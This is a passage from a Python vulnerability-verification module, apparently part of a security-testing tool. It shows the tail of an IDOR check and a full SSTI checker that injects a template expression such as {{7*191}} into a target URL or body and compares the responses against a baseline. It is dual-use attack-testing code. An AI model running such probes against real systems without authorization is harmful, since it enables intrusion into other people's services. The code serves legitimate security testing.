    negative = (f"负向对照：{low_label} 访问 {neg_target} 返回 HTTP {nst}，不含受害标记；"
                "同一对象在匿名/对照身份下不可读（或 control_url 不含标记）。")
    oracle = ("身份×对象对照 oracle：同一对象 URL，高权/低权两个不同凭据均读到对象专属标记，"
              "而匿名/control_url 不命中；标记只在目标对象响应中出现。")
    wb = await _bridge_verify_success(
        ctx, int(finding_id or 0), source="verify_idor", url=target,
        hint_urls=[target],
        exchange_payloads=[victim_payload, attack_payload, neg_payload],
        success_detail=detail, positive=positive, negative=negative,
        oracle=oracle, evidence_quotes="\n".join(quotes), proof_level=3,
        note=f"verify_idor 独立复现：{detail[:300]}",
        minimal_request=f"{base['method']} {target} (victim #{vcid} / {low_label})",
        scope_asset=target,
        retests=[f"verify_idor: victim HTTP {vst}, attacker HTTP {ast}, control HTTP {nst}"],
        extra={"kind": "access_control", "victim_credential_id": vcid,
               "attacker_credential_id": acid, "control_url": neg_target,
               "expect_contains": marker[:200]},
        tokens=[marker] if len(marker) >= 6 else [],
    )
    return json.dumps({
        **base, "verdict": "reproduced", "writeback": wb,
        "victim": {"status": vst, "len": victim.get("len")},
        "attacker": {"status": ast, "len": attacker.get("len")},
        "control": {"url": neg_target, "status": nst,
                    "contains_marker": False},
        "exchange_refs": wb.get("exchange_refs") or [],
        "note": "已完成越权对照并经 proof gate 回写；若 writeback.gate=gap 查看 proof gap。",
    }, ensure_ascii=False)[:12000]


class VerifySstiArgs(BaseModel):
    url: str = Field(default="", description="请求 URL；可含 {{payload}} 占位符")
    method: str = Field(default="", description="GET/POST/...；留空时 body_template 非空用 POST，否则 GET")
    headers: dict[str, str] = Field(default_factory=dict)
    body_template: str = Field(default="", description="请求体模板，含 {{payload}}")
    baseline_value: str = Field(default="qsight_baseline", description="负向对照输入（原样文本，不应触发求值）")
    payload: str = Field(description="模板表达式载荷，如 {{7*191}}")
    expect_contains: str = Field(min_length=2, description="仅 payload 求值后出现的标记，如 1337")
    repeat: int = Field(default=2, ge=1, le=4, description="payload/baseline 各重复次数")
    finding_id: int = Field(default=0)
    timeout_s: float = Field(default=25.0)


async def verify_ssti(ctx: Any, url: str = "", method: str = "",
                      headers: dict[str, str] | None = None,
                      body_template: str = "", baseline_value: str = "qsight_baseline",
                      payload: str = "", expect_contains: str = "",
                      repeat: int = 2, finding_id: int = 0,
                      timeout_s: float = 25.0) -> str:
    """SSTI 求值 oracle：同一模板位点注入 baseline 与表达式，只有表达式产出标记。

    必须由 worker 提供真实模板上下文与已通过 ``template_probe`` 的载荷；本工具
    只负责重复正/负对照、记录 exchange 并经 proof bridge 升级。仅报错、仅原样
    反射、baseline 也命中标记都不构成 SSTI。
    """
    target = str(url or "").strip()
    body_tpl = str(body_template or "")
    marker = str(expect_contains or "")
    payload_s = str(payload or "")
    reps = max(1, min(4, int(repeat or 1)))
    meth = str(method or ("POST" if body_tpl else "GET")).upper()
    base: dict[str, Any] = {
        "kind": "ssti", "url": target, "method": meth, "verdict": "unknown",
        "payload": payload_s, "expect_contains": marker, "writeback": None,
    }
    if not payload_s or not marker:
        return json.dumps({**base, "error": "需要 payload 与 expect_contains"}, ensure_ascii=False)[:4000]
    if "{{payload}}" not in target and "{{payload}}" not in body_tpl:
        return json.dumps({**base, "error": "url 或 body_template 必须包含 {{payload}} 占位符"}, ensure_ascii=False)[:4000]

    timeout = float(timeout_s or 25)

    async def _one(value: str) -> dict[str, Any]:
        u = target.replace("{{payload}}", quote(value, safe="")) if "{{payload}}" in target else target
        b = body_tpl.replace("{{payload}}", value) if "{{payload}}" in body_tpl else ""
        return await _http_one(ctx, meth, u, headers=headers or {}, body=b,
                               timeout=timeout, follow_redirects=True, body_limit=8000)

    baselines: list[dict[str, Any]] = []
    attacks: list[dict[str, Any]] = []
    for _ in range(reps):
        baselines.append(await _one(str(baseline_value or "qsight_baseline")))
        attacks.append(await _one(payload_s))
    if any(not r.get("ok") for r in baselines + attacks):
        return json.dumps({**base, "error": "baseline 或 payload 请求失败",
                           "baseline": [r.get("error") for r in baselines],
                           "attacks": [r.get("error") for r in attacks]}, ensure_ascii=False)[:6000]
    if any(marker in str(r.get("body") or "") for r in baselines):
        return json.dumps({**base, "error": "baseline 响应已包含 expect_contains；标记不唯一，"
                                           "请换随机算术结果/唯一标记",
                           "baseline_status": [r.get("status") for r in baselines]},
                          ensure_ascii=False)[:6000]
    if not all(marker in str(r.get("body") or "") for r in attacks):
        return json.dumps({**base, "error": "payload 响应未稳定包含 expect_contains",
                           "attacks_status": [r.get("status") for r in attacks],
                           "attacks_len": [r.get("len") for r in attacks]},
                          ensure_ascii=False)[:6000]

    # At least one payload response must materially differ from its baseline
    # (marker insertion could be a reflection of a literal marker; reject that).
    if marker in payload_s and all(
            str(a.get("body") or "") == str(b.get("body") or "")
            for a, b in zip(attacks, baselines)):
        return json.dumps({**base, "error": "payload 响应与 baseline 完全相同；疑似只回显/未求值"},
                          ensure_ascii=False)[:6000]

    resp_headers = attacks[0].get("headers") or {}
    attack_url = (target.replace("{{payload}}", quote(payload_s, safe=""))
                  if "{{payload}}" in target else target)
    baseline_url = (target.replace("{{payload}}", quote(str(baseline_value or ""), safe=""))
                    if "{{payload}}" in target else target)
    payloads: list[dict[str, Any]] = []
    for r in baselines:
        payloads.append(_exchange_payload(
            method=meth, url=baseline_url, status=int(r.get("status") or 0),
            req_body=body_tpl.replace("{{payload}}", str(baseline_value or "")),
            resp_body=str(r.get("body") or ""),
            req_headers={"qsight-probe": "baseline"}, resp_headers=r.get("headers") or {}))
    for r in attacks:
        payloads.append(_exchange_payload(
            method=meth, url=attack_url, status=int(r.get("status") or 0),
            req_body=body_tpl.replace("{{payload}}", payload_s),
            resp_body=str(r.get("body") or ""),
            req_headers={"qsight-probe": "payload"}, resp_headers=resp_headers))
    quotes: list[str] = []
    for r in attacks:
        for line in str(r.get("body") or "").splitlines():
            if marker in line:
                quotes.append(line.strip()[:240])
                if len(quotes) >= 4:
                    break
        if len(quotes) >= 4:
            break
    if not quotes:
        quotes = [marker[:240]]
    first_a, first_b = attacks[0], baselines[0]
    detail = (f"verify_ssti：{meth} {target} 载荷 {payload_s[:120]!r} 重复 {reps} 次均出现 "
              f"{marker[:80]!r}；baseline 重复 {reps} 次均无该标记")
    positive = (f"求值正对照：payload={payload_s[:160]!r} 的 {reps} 次响应均 HTTP "
                f"{first_a.get('status')} 且含 {marker[:80]!r}（响应片段 {str(first_a.get('body'))[:160]!r}）")
    negative = (f"负向对照：baseline={str(baseline_value or '')[:80]!r} 的 {reps} 次响应均不含 "
                f"{marker[:80]!r}；说明标记来自模板求值而非页面常量/回显")
    oracle = ("同模板位点、同请求上下文的正/负对照：baseline 与表达式 payload 只差求值语义，"
              "marker 仅出现在 payload 响应中且重复稳定。")
    wb = await _bridge_verify_success(
        ctx, int(finding_id or 0), source="verify_ssti", url=attack_url,
        exchange_payloads=payloads, success_detail=detail, positive=positive,
        negative=negative, oracle=oracle, evidence_quotes="\n".join(quotes),
        proof_level=3, note=f"verify_ssti 独立复现：{detail[:300]}",
        minimal_request=f"{meth} {attack_url} payload={payload_s[:300]} body={body_tpl[:300]}",
        scope_asset=attack_url,
        retests=[f"verify_ssti: repeats={reps}, method={meth}, marker={marker[:60]}"],
        extra={"payload": payload_s[:300], "baseline_value": str(baseline_value or "")[:200],
               "expect_contains": marker[:200], "method": meth},
        tokens=[marker] if len(marker) >= 6 else [],
    )
    return json.dumps({
        **base, "verdict": "reproduced", "writeback": wb,
        "baseline_status": [r.get("status") for r in baselines],
        "attack_status": [r.get("status") for r in attacks],
        "exchange_refs": wb.get("exchange_refs") or [],
        "note": "已按 SSTI 求值 oracle 重复对照并尝试经 proof bridge 升级 linked finding。",
    }, ensure_ascii=False)[:12000]


__all__ = ["VerifySSRFArgs", "verify_ssrf", "VerifyHTTPArgs", "verify_http",
           "VerifySessionArgs", "verify_session",
           "VerifyTakeoverArgs", "verify_takeover",
           "VerifyBusinessArgs", "verify_business", "VerifyTimingArgs", "verify_timing",
           "VerifySqliArgs", "verify_sqli",
           "VerifyEvmArgs", "verify_evm",
           "VerifyIdorArgs", "verify_idor", "VerifySstiArgs", "verify_ssti"]
